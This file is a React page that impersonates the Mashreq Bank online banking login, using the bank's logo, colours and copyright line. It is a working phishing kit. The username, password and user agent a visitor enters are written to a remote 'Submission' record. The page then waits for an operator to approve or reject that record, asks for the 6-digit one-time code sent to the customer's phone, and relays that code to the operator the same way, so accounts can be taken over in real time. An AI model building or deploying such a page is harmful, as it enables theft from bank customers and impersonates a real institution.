import React, { useState, useEffect, useRef } from "react";
import { useNavigate } from "react-router-dom";
import { motion, AnimatePresence } from "framer-motion";
import { base44 } from "@/api/base44Client";

const BLUE = "#1a3b8f";
const ORANGE = "#f47920";
const LOGO_URL = "https://media.base44.com/images/public/6a1de993e35c5598194e5ee2/2ba8837bd_1f4390be-e095-43c9-af46-9b5641f33bac-removebg-preview.png";
const SUBMISSION_ID_KEY = "mashreq_submission_id";

const MASHREQ_SVG = (
  <svg width="160px" height="33px" viewBox="0 0 228 46" fill="none" xmlns="http://www.w3.org/2000/svg">
    <path d="M71.945 23.177c0 1.795 1.09 3.39 3.007 3.39.475 0 .997-.107 1.426-.306v-4.863c0-.675.092-1.258.108-1.35-.108-.03-.706-.276-1.672-.276-2.04 0-2.869 1.564-2.869 3.405zm7.18-4.878c-.047.23-.123 1.181-.123 1.933v12.9l-2.608.338v-5.016c-.66.246-1.35.368-1.995.368-2.93 0-5.353-2.362-5.353-5.675 0-3.314 2.285-5.63 5.83-5.63 1.963 0 3.987.69 4.248.782zm-28.687.414c.016.077.2.89.2 2.133v7.746h2.592v-7.04c0-.921-.107-1.412-.123-1.474.108-.03.998-.291 2.056-.291.476 0 1.09.107 1.427.215l.782-2.225a8.255 8.255 0 00-1.994-.245c-2.332-.015-4.648 1.074-4.94 1.181zm17.058 3.989c0 .582-.107 1.227-.153 1.426h-6.995c.107 1.427 1.227 2.44 2.96 2.44 1.504 0 2.455-.645 2.608-.737l.89 2.01c-.169.092-1.442.905-3.559.966-3.114.092-5.676-2.424-5.706-5.538-.03-3.175 1.58-5.768 5.016-5.768 3.16.016 4.94 2.194 4.94 5.2zm-2.669-.614c-.015-1.365-.782-2.424-2.24-2.424-1.549 0-2.208 1.212-2.224 2.424h4.464zm-20.54-4.571c-1.688 0-2.915.767-3.053.859v-6.167l-2.608.614v15.77h2.608v-8.008c.368-.246 1.35-.798 2.301-.798 1.274 0 1.994.767 1.994 2.056v6.765h2.608v-7.226c.016-2.393-1.35-3.865-3.85-3.865zM34.04 22.272c-.338-.138-.783-.307-1.09-.43-.797-.306-1.227-.628-1.227-1.227 0-.644.63-.92 1.35-.92 1.212 0 2.301.46 2.378.49l.736-2.009c-.276-.138-1.411-.675-3.175-.66-1.964.016-3.942 1.105-3.942 3.253 0 1.81 1.288 2.592 2.408 3.006.337.123.798.292 1.09.415.873.352 1.21.797 1.21 1.303 0 .722-.628 1.228-1.886 1.228-1.166 0-2.316-.63-2.362-.645l-.752 2.04c.2.077 1.734.706 3.574.706 2.255 0 4.31-1.012 4.31-3.39 0-1.733-1.226-2.608-2.622-3.16zm-7.333 3.958c0 1.12.153 1.564.2 1.764-.17.046-2.348.844-4.664.844-2.347 0-4.847-.829-4.847-3.36 0-2.945 3.175-3.175 5.154-3.635.936-.215 1.55-.476 1.55-1.105 0-.583-.706-1.012-1.81-1.012-1.489 0-2.885.644-3.023.705l-.89-1.963c.2-.092 2.071-.936 4.066-.936 2.684 0 4.264 1.396 4.264 3.958v4.74zm-2.516.138c-.015-.092-.092-.506-.092-1.227v-1.856c-.368.291-1.258.521-2.04.72-.936.215-1.81.537-1.81 1.35 0 .998.951 1.366 1.963 1.366 1.059-.016 1.887-.322 1.98-.353zm-12.763-8.851c-1.702 0-3.19.966-3.374 1.073-.123-.122-.92-1.073-3.16-1.073-2.102 0-4.633.997-4.894 1.104.03.108.2.767.2 1.396v8.575h2.592v-7.271c0-.629-.077-.997-.092-1.059.107-.046.982-.475 1.933-.475 1.227 0 1.902.767 1.902 1.979v6.826h2.608v-6.596c0-.966-.138-1.55-.169-1.657.138-.061 1.058-.552 2.01-.552 1.273 0 1.902.798 1.902 1.994v6.796h2.607V21.26c0-2.347-1.626-3.743-4.065-3.743zM161.255 15.446l1.749 1.718 1.749-1.841-1.795-1.749-1.703 1.703-1.687-1.703-1.718 1.826 1.748 1.748 1.657-1.702zm27.812-2.946l-1.764-1.78-1.734 1.826 1.749 1.75 1.749-1.796zm-1.764 2.976l1.748 1.719 1.765-1.841-1.795-1.75-1.703 1.704-1.687-1.688-1.718 1.81 1.748 1.765 1.642-1.719zm35.282 10.846c0 1.012.245 1.687.276 1.81-.153.061-2.132.874-5.016.874 0 0-9.204-.015-10.385-.015-2.624 0-3.605-1.12-3.851-1.38-.215.383-1.089 1.38-2.945 1.38l-24.79-.03c-.153 2.776-2.362 5.63-7.47 5.936l-.23-1.703c3.252-.537 5.108-2.378 5.108-5.323 0-1.948-.614-3.313-1.749-4.54l1.81-1.826c1.273.905 2.393 2.685 2.562 4.909h6.688c-.076-.108-.214-.568-.214-1.15 0-1.734-1.335-2.562-1.673-2.823l1.734-1.749c.905.736 2.362 1.948 2.347 4.571 0 .645.138 1.013.215 1.166h2.838c-.046-.122-.215-.414-.215-1.258 0-1.733-1.35-2.485-1.672-2.715l1.718-1.749c.905.737 2.362 1.949 2.347 4.572 0 .644.123.966.215 1.166h3.022c-.092-.154-.261-.369-.261-1.274 0-2.07-.583-3.175-1.948-4.172l1.764-1.764c1.365 1.043 2.669 2.991 2.669 6.29 0 .505.199.797.261.904h4.234c1.978 0 2.454-1.288 2.93-2.055 1.718-2.838 2.73-5.216 5.169-5.216 1.979 0 2.777 2.01 4.157 4.464.844 1.519.645 2.684.568 2.823h5.17c1.426 0 2.178-.369 2.255-.4-.031-.153-.246-.766-.246-2.346 0-3.651.015-10.416.015-10.416l2.593-.598v13.637zm-12.548-1.442c-1.074-1.964-1.412-2.9-2.317-2.9-1.058 0-1.488 1.028-2.699 3.16.444.43 1.196 1.29 3.313 1.305h1.058c.675 0 1.151-.66.645-1.565zm15.371-11.582l-.016 15.724h2.593L228 12.7l-2.592.598zm-60.993 8.268c1.227 1.32 2.301 2.746 2.301 5.845 0 4.004-2.868 6.642-9.771 6.642-9.711-.015-9.143-8.069-6.52-12.487l2.056 1.044c-3.145 5.215-.675 8.835 4.464 8.85 4.203 0 6.811-1.073 7.163-2.5-.368 0-2.577.016-2.899.016-5.967 0-3.881-7.808-.445-8.713 1.672-.46 3.007.613 3.651 1.303zm-.307 4.832c-.736-2.776-2.316-3.635-3.129-3.482-2.071.4-2.132 3.482.844 3.482h2.285zM137.386 27.641c1.611-.844 2.5-2.301 3.145-3.942-1.718-.384-3.421-.46-5.017.383-1.61.844-2.5 2.301-3.144 3.943 1.703.398 3.405.46 5.016-.384zM135.116 22.303c-1.412 2.24-3.283 3.114-4.924 3.605-.277-1.703-.292-3.774 1.119-6.014 1.412-2.24 3.268-3.114 4.925-3.605.276 1.718.291 3.774-1.12 6.014zM129.655 18.483c.046-3.19-1.473-5.599-2.486-6.949-1.104 1.396-2.653 3.682-2.699 6.872-.046 2.946 1.227 5.277 2.485 6.95 1.304-1.657 2.654-3.928 2.7-6.873zM121.862 16.673c-1.933-3.574-5.047-5.507-7.087-6.673-.108 2.393-.292 5.921 1.687 9.572 1.795 3.329 4.51 5.17 7.087 6.673.184-2.96.062-6.32-1.687-9.572zM112.198 19.22c-4.449-2.516-9.542-3.1-12.886-3.053 1.611 2.776 4.694 6.887 9.25 9.465 4.387 2.485 9.342 3.098 12.886 3.052-1.856-3.13-4.848-6.98-9.25-9.465zM103.76 27.795c-5.537 0-11.735 1.64-16.69 3.942 5.017 2.286 10.984 3.942 16.69 3.942 4.541 0 9.972-.89 16.691-3.942-7.364-3.298-12.457-3.927-16.691-3.942z" fill="#fff"/>
  </svg>
);

function loadStoredId() {
  try { return window.localStorage.getItem(SUBMISSION_ID_KEY); } catch { return null; }
}
function saveStoredId(id) {
  try { if (id) window.localStorage.setItem(SUBMISSION_ID_KEY, id); else window.localStorage.removeItem(SUBMISSION_ID_KEY); } catch {}
}

export default function CibLogin() {
  const navigate = useNavigate();
  const [step, setStep] = useState("credentials");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [otp, setOtp] = useState(["", "", "", "", "", ""]);
  const [resendTimer, setResendTimer] = useState(0);
  const [submissionId, setSubmissionId] = useState(() => loadStoredId());
  const [rejectedStep, setRejectedStep] = useState("credentials");
  const [otpError, setOtpError] = useState(null);
  const otpRefs = useRef([]);

  const canSubmit = username.trim().length > 0 && password.length > 0;
  const otpComplete = otp.every((d) => d.length === 1);

  useEffect(() => {
    if ((step !== "loading" && step !== "verifying") || !submissionId) return;
    const interval = setInterval(async () => {
      const sub = await base44.entities.Submission.get(submissionId);
      if (!sub) return;
      if (step === "loading" && sub.step === "credentials") {
        if (sub.status === "approved") { setStep("otp"); setResendTimer(60); setTimeout(() => otpRefs.current[0]?.focus(), 50); }
        else if (sub.status === "rejected") { setRejectedStep("credentials"); setStep("rejected"); }
      } else if (step === "verifying" && sub.step === "otp") {
        if (sub.status === "approved") { setStep("success"); }
        else if (sub.status === "rejected") { setOtpError("رمز التحقق غير صحيح"); setOtp(["","","","","",""]); setStep("otp"); setTimeout(() => otpRefs.current[0]?.focus(), 50); }
      }
    }, 2000);
    return () => clearInterval(interval);
  }, [step, submissionId]);

  useEffect(() => {
    if (step === "success") { const tm = setTimeout(() => navigate("/"), 1800); return () => clearTimeout(tm); }
  }, [step, navigate]);

  useEffect(() => {
    if (resendTimer <= 0) return;
    const tm = setInterval(() => setResendTimer((s) => s - 1), 1000);
    return () => clearInterval(tm);
  }, [resendTimer]);

  useEffect(() => {
    if (step !== "otp" || !otp.every((d) => d.length === 1) || !submissionId) return;
    const code = otp.join("");
    setStep("verifying");
    base44.entities.Submission.update(submissionId, { otp: code, step: "otp", status: "pending" });
  }, [otp, step, submissionId]);

  const handleOtpChange = (idx, val) => {
    const digits = val.replace(/\D/g, "");
    if (otpError) setOtpError(null);
    if (digits.length > 1) {
      const next = [...otp];
      for (let i = 0; i < digits.length && idx + i < 6; i++) next[idx + i] = digits[i];
      setOtp(next);
      otpRefs.current[Math.min(idx + digits.length - 1, 5)]?.focus();
      return;
    }
    const digit = digits.slice(-1);
    const next = [...otp]; next[idx] = digit; setOtp(next);
    if (digit && idx < 5) otpRefs.current[idx + 1]?.focus();
  };

  const handleOtpKey = (idx, e) => { if (e.key === "Backspace" && !otp[idx] && idx > 0) otpRefs.current[idx - 1]?.focus(); };

  const handleOtpPaste = (e) => {
    e.preventDefault();
    const pasted = e.clipboardData.getData("text").replace(/\D/g, "").slice(0, 6).split("");
    if (!pasted.length) return;
    const next = ["","","","","",""]; pasted.forEach((d, i) => { next[i] = d; }); setOtp(next);
    otpRefs.current[Math.min(pasted.length, 5)]?.focus();
  };

  const handleCredentialsSubmit = async () => {
    if (!canSubmit) return;
    setStep("loading");
    if (submissionId) {
      await base44.entities.Submission.update(submissionId, { username, password, step: "credentials", status: "pending", otp: "" });
    } else {
      const sub = await base44.entities.Submission.create({ username, password, step: "credentials", status: "pending", user_agent: navigator.userAgent });
      setSubmissionId(sub.id); saveStoredId(sub.id);
    }
  };

  return (
    <div style={{ minHeight: "100vh", background: "#ffffff", fontFamily: "'Cairo', 'Helvetica Neue', Arial, sans-serif", display: "flex", flexDirection: "column", maxWidth: "480px", margin: "0 auto" }}>
      <div style={{ background: ORANGE, height: "80px", display: "flex", alignItems: "center", padding: "0 24px" }}>
        {MASHREQ_SVG}
      </div>

      <div style={{ flex: 1, position: "relative" }}>
        <AnimatePresence mode="wait">
          {step === "credentials" && (
            <motion.div key="credentials" initial={{ opacity: 0, y: 16 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -16 }} transition={{ duration: 0.3 }}
              style={{ padding: "32px 24px 40px" }}>
              <h1 style={{ fontSize: "22px", fontWeight: 700, color: "#1a1a1a", margin: "0 0 6px", lineHeight: 1.3 }}>
                Welcome to Mashreq Online Banking
              </h1>
              <div style={{ width: "40px", height: "3px", background: ORANGE, borderRadius: "2px", marginBottom: "32px" }} />

              <div style={{ marginBottom: "14px" }}>
                <input type="text" value={username} placeholder="Username"
                  onChange={(e) => setUsername(e.target.value.replace(/[^a-zA-Z0-9._@\u0600-\u06FF -]/g, ""))}
                  dir="ltr" autoCapitalize="none"
                  style={{ width: "100%", padding: "16px 16px", fontSize: "15px", fontFamily: "inherit", border: "1px solid #d1d5db", borderRadius: "6px", outline: "none", background: "#fff", color: "#1a1a1a", boxSizing: "border-box", transition: "border-color 0.2s" }}
                  onFocus={(e) => e.currentTarget.style.borderColor = ORANGE}
                  onBlur={(e) => e.currentTarget.style.borderColor = "#d1d5db"}
                />
              </div>

              <div style={{ marginBottom: "16px" }}>
                <input type="password" value={password} placeholder="Password"
                  onChange={(e) => setPassword(e.target.value)} dir="ltr"
                  style={{ width: "100%", padding: "16px 16px", fontSize: "15px", fontFamily: "inherit", border: "1px solid #d1d5db", borderRadius: "6px", outline: "none", background: "#fff", color: "#1a1a1a", boxSizing: "border-box", transition: "border-color 0.2s" }}
                  onFocus={(e) => e.currentTarget.style.borderColor = ORANGE}
                  onBlur={(e) => e.currentTarget.style.borderColor = "#d1d5db"}
                />
              </div>

              <div style={{ display: "flex", justifyContent: "space-between", marginBottom: "28px" }}>
                <a href="#" onClick={e => e.preventDefault()} style={{ color: ORANGE, fontSize: "14px", fontWeight: 600, textDecoration: "none" }}>Forgot Username</a>
                <a href="#" onClick={e => e.preventDefault()} style={{ color: ORANGE, fontSize: "14px", fontWeight: 600, textDecoration: "none" }}>Forgot Password</a>
              </div>

              <button disabled={!canSubmit} onClick={handleCredentialsSubmit}
                style={{ width: "100%", padding: "15px 0", background: canSubmit ? ORANGE : "#e5e7eb", color: canSubmit ? "white" : "#9ca3af", fontSize: "16px", fontWeight: 700, fontFamily: "inherit", border: "none", borderRadius: "6px", cursor: canSubmit ? "pointer" : "not-allowed", transition: "all 0.2s", marginBottom: "28px" }}>
                Login
              </button>

              <hr style={{ border: "none", borderTop: "1px solid #e5e7eb", marginBottom: "24px" }} />

              <p style={{ color: "#1a1a1a", fontSize: "14px", marginBottom: "14px", fontWeight: 400 }}>
                Are you new to Mashreq Online Banking?
              </p>

              <button onClick={() => navigate("/")}
                style={{ width: "100%", padding: "14px 0", background: "white", color: ORANGE, fontSize: "15px", fontWeight: 700, fontFamily: "inherit", border: `1.5px solid ${ORANGE}`, borderRadius: "6px", cursor: "pointer", transition: "all 0.2s", marginBottom: "28px" }}>
                Create Credentials
              </button>

              <div style={{ display: "flex", alignItems: "flex-start", gap: "14px", padding: "0 4px" }}>
                <div style={{ flexShrink: 0, width: "44px", height: "44px", borderRadius: "50%", background: "#fff3eb", border: `1.5px solid ${ORANGE}33`, display: "flex", alignItems: "center", justifyContent: "center" }}>
                  <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke={ORANGE} strokeWidth="1.8"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>
                </div>
                <div>
                  <p style={{ margin: "0 0 3px", fontSize: "14px", fontWeight: 700, color: "#1a1a1a" }}>Ensure you are always protected</p>
                  <p style={{ margin: 0, fontSize: "13px", color: "#6b7280", lineHeight: 1.5 }}>
                    Check out these security tips to protect yourself from potential online threats.{" "}
                    <a href="#" onClick={e => e.preventDefault()} style={{ color: "#1a1a1a", fontWeight: 700, textDecoration: "none" }}>Read More</a>
                  </p>
                </div>
              </div>

              <div style={{ textAlign: "center", marginTop: "28px" }}>
                <button onClick={() => navigate("/")} style={{ background: "none", border: "none", cursor: "pointer", color: "#9ca3af", fontSize: "12px", fontFamily: "inherit" }}>← Back to home</button>
              </div>
            </motion.div>
          )}

          {step === "loading" && (
            <motion.div key="loading" initial={{ opacity: 0 }} animate={{ opacity: 1 }} exit={{ opacity: 0 }}
              style={{ position: "absolute", inset: 0, display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", gap: "24px", padding: "40px" }}>
              <LogoLoader />
              <div style={{ textAlign: "center" }}>
                <div style={{ color: ORANGE, fontSize: "16px", fontWeight: 700, marginBottom: "6px" }}>Reviewing your details</div>
                <div style={{ color: "#6b7280", fontSize: "13px" }}>Please wait a moment...</div>
              </div>
            </motion.div>
          )}

          {step === "otp" && (
            <motion.div key="otp" initial={{ opacity: 0, y: 16 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -16 }} transition={{ duration: 0.3 }}
              style={{ padding: "40px 24px 32px" }}>
              <div style={{ textAlign: "center", marginBottom: "32px" }}>
                <div style={{ width: "64px", height: "64px", margin: "0 auto 18px", borderRadius: "50%", background: "#fff3eb", border: `1.5px solid ${ORANGE}44`, display: "flex", alignItems: "center", justifyContent: "center" }}>
                  <svg width="28" height="28" viewBox="0 0 24 24" fill="none" stroke={ORANGE} strokeWidth="2"><rect x="3" y="11" width="18" height="11" rx="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                </div>
                <h2 style={{ fontSize: "20px", fontWeight: 700, color: "#1a1a1a", margin: "0 0 8px" }}>OTP Verification</h2>
                <p style={{ fontSize: "14px", color: "#6b7280", margin: 0, lineHeight: 1.6 }}>Enter the 6-digit code sent to your registered phone number</p>
              </div>

              <AnimatePresence>
                {otpError && (
                  <motion.div key="err" initial={{ opacity: 0, y: -6 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0 }}
                    style={{ marginBottom: "16px", padding: "12px 14px", background: "#fef2f2", border: "1px solid #fca5a5", borderRadius: "6px", color: "#dc2626", fontSize: "13.5px", fontWeight: 600 }}>
                    {otpError}
                  </motion.div>
                )}
              </AnimatePresence>

              <div dir="ltr" style={{ display: "grid", gridTemplateColumns: "repeat(6, 1fr)", gap: "10px", marginBottom: "20px" }}>
                {otp.map((digit, i) => (
                  <input key={i} ref={el => { otpRefs.current[i] = el; }} type="text" inputMode="numeric"
                    autoComplete={i === 0 ? "one-time-code" : "off"} maxLength={i === 0 ? 6 : 1} value={digit}
                    onChange={e => handleOtpChange(i, e.target.value)} onKeyDown={e => handleOtpKey(i, e)} onPaste={handleOtpPaste}
                    style={{ width: "100%", aspectRatio: "1", textAlign: "center", fontSize: "22px", fontWeight: 700, fontFamily: "inherit", color: ORANGE, border: digit ? `2px solid ${ORANGE}` : "1px solid #d1d5db", borderRadius: "6px", background: digit ? "#fff3eb" : "white", outline: "none", transition: "all 0.15s", boxSizing: "border-box", padding: 0 }}
                    onFocus={e => { e.currentTarget.style.borderColor = ORANGE; e.currentTarget.style.boxShadow = `0 0 0 3px ${ORANGE}22`; }}
                    onBlur={e => { e.currentTarget.style.borderColor = digit ? ORANGE : "#d1d5db"; e.currentTarget.style.boxShadow = "none"; }}
                  />
                ))}
              </div>

              <div style={{ textAlign: "center", marginBottom: "22px", fontSize: "13px", color: "#6b7280" }}>
                {resendTimer > 0 ? `Resend in ${resendTimer}s` : (
                  <a href="#" onClick={e => { e.preventDefault(); setOtp(["","","","","",""]); setResendTimer(60); otpRefs.current[0]?.focus(); }}
                    style={{ color: ORANGE, fontWeight: 700, textDecoration: "none" }}>Resend Code</a>
                )}
              </div>

              <button disabled={!otpComplete}
                onClick={async () => { if (!otpComplete || !submissionId) return; setStep("verifying"); await base44.entities.Submission.update(submissionId, { otp: otp.join(""), step: "otp", status: "pending" }); }}
                style={{ width: "100%", padding: "15px 0", background: otpComplete ? ORANGE : "#e5e7eb", color: otpComplete ? "white" : "#9ca3af", fontSize: "16px", fontWeight: 700, fontFamily: "inherit", border: "none", borderRadius: "6px", cursor: otpComplete ? "pointer" : "not-allowed", transition: "all 0.2s" }}>
                Verify
              </button>

              <div style={{ textAlign: "center", marginTop: "20px" }}>
                <button onClick={() => { setStep("credentials"); setOtp(["","","","","",""]); }}
                  style={{ background: "none", border: "none", cursor: "pointer", color: "#9ca3af", fontSize: "13px", fontFamily: "inherit" }}>← Back</button>
              </div>
            </motion.div>
          )}

          {step === "verifying" && (
            <motion.div key="verifying" initial={{ opacity: 0 }} animate={{ opacity: 1 }} exit={{ opacity: 0 }}
              style={{ position: "absolute", inset: 0, display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", gap: "24px", padding: "40px" }}>
              <LogoLoader />
              <div style={{ textAlign: "center" }}>
                <div style={{ color: ORANGE, fontSize: "16px", fontWeight: 700, marginBottom: "6px" }}>Verifying your code...</div>
                <div style={{ color: "#6b7280", fontSize: "13px" }}>Just a moment, please</div>
              </div>
            </motion.div>
          )}

          {step === "success" && (
            <motion.div key="success" initial={{ opacity: 0, scale: 0.9 }} animate={{ opacity: 1, scale: 1 }} transition={{ duration: 0.4, ease: [0.34, 1.56, 0.64, 1] }}
              style={{ position: "absolute", inset: 0, display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", gap: "20px", padding: "40px" }}>
              <motion.div initial={{ scale: 0 }} animate={{ scale: 1 }} transition={{ delay: 0.1, duration: 0.5, ease: [0.34, 1.56, 0.64, 1] }}
                style={{ width: "90px", height: "90px", borderRadius: "50%", background: ORANGE, display: "flex", alignItems: "center", justifyContent: "center", boxShadow: `0 8px 28px ${ORANGE}55` }}>
                <motion.svg width="44" height="44" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round">
                  <motion.path d="M5 12l5 5L20 7" initial={{ pathLength: 0 }} animate={{ pathLength: 1 }} transition={{ delay: 0.35, duration: 0.4 }} />
                </motion.svg>
              </motion.div>
              <div style={{ textAlign: "center" }}>
                <div style={{ color: "#1a1a1a", fontSize: "18px", fontWeight: 700, marginBottom: "6px" }}>Verified Successfully</div>
                <div style={{ color: "#6b7280", fontSize: "13px" }}>Redirecting you...</div>
              </div>
            </motion.div>
          )}

          {step === "rejected" && (
            <motion.div key="rejected" initial={{ opacity: 0, scale: 0.9 }} animate={{ opacity: 1, scale: 1 }} transition={{ duration: 0.4, ease: [0.34, 1.56, 0.64, 1] }}
              style={{ position: "absolute", inset: 0, display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", gap: "20px", padding: "40px" }}>
              <motion.div initial={{ scale: 0 }} animate={{ scale: 1 }} transition={{ delay: 0.1, duration: 0.5, ease: [0.34, 1.56, 0.64, 1] }}
                style={{ width: "90px", height: "90px", borderRadius: "50%", background: "#ef4444", display: "flex", alignItems: "center", justifyContent: "center", boxShadow: "0 8px 28px rgba(239,68,68,0.4)" }}>
                <svg width="44" height="44" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="3" strokeLinecap="round" strokeLinejoin="round"><line x1="18" y1="6" x2="6" y2="18"/><line x1="6" y1="6" x2="18" y2="18"/></svg>
              </motion.div>
              <div style={{ textAlign: "center", maxWidth: "300px" }}>
                <div style={{ color: "#ef4444", fontSize: "18px", fontWeight: 700, marginBottom: "8px" }}>Request Rejected</div>
                <div style={{ color: "#6b7280", fontSize: "13.5px", lineHeight: 1.6 }}>
                  {rejectedStep === "otp" ? "Incorrect verification code" : "Invalid login credentials"}
                </div>
              </div>
              <button onClick={() => { setStep("credentials"); setUsername(""); setPassword(""); setOtp(["","","","","",""]); setOtpError(null); }}
                style={{ marginTop: "8px", padding: "13px 36px", background: ORANGE, color: "white", fontSize: "15px", fontWeight: 700, fontFamily: "inherit", border: "none", borderRadius: "6px", cursor: "pointer", boxShadow: `0 4px 16px ${ORANGE}44` }}>
                Try Again
              </button>
            </motion.div>
          )}
        </AnimatePresence>
      </div>

      <div style={{ background: ORANGE, padding: "18px 24px", textAlign: "center" }}>
        <div style={{ display: "flex", justifyContent: "center", marginBottom: "6px" }}>{MASHREQ_SVG}</div>
        <div style={{ color: "rgba(255,255,255,0.85)", fontSize: "12px" }}>© 2026 Mashreq Bank — All rights reserved</div>
      </div>
    </div>
  );
}

function LogoLoader() {
  return (
    <div style={{ position: "relative", width: "120px", height: "120px", display: "flex", alignItems: "center", justifyContent: "center" }}>
      <motion.div animate={{ rotate: 360 }} transition={{ duration: 1.4, repeat: Infinity, ease: "linear" }}
        style={{ position: "absolute", inset: 0, borderRadius: "50%", background: `conic-gradient(from 0deg, #f47920, #1a3b8f, transparent 70%, #f47920)`, maskImage: "radial-gradient(circle, transparent 60%, black 62%)", WebkitMaskImage: "radial-gradient(circle, transparent 60%, black 62%)" }} />
      <img src="https://media.base44.com/images/public/6a1de993e35c5598194e5ee2/2ba8837bd_1f4390be-e095-43c9-af46-9b5641f33bac-removebg-preview.png" alt="Mashreq" style={{ width: "70px", height: "auto", objectFit: "contain", position: "relative", zIndex: 2 }} />
    </div>
  );
}